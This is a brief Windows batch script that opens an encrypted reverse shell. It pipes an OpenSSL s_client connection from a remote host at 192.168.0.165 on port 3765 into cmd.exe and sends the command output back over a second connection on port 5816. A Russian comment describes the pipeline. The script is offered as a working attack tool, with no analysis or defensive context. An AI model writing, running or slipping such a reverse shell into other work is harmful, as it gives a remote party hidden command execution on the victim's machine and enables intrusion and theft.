@echo off

cd %USERPROFILE%

set OPENSSL_PATH="C:\Program Files\OpenSSL-Win64\bin\openssl.exe"
set TARGET_IP=192.168.0.165

:: Запуск конвейера: читаем из порта 3765 -> выполняем в cmd -> отправляем ответ в порт 5816
%OPENSSL_PATH% s_client -quiet -connect %TARGET_IP%:3765 | cmd.exe /q | %OPENSSL_PATH% s_client -quiet -connect %TARGET_IP%:5816
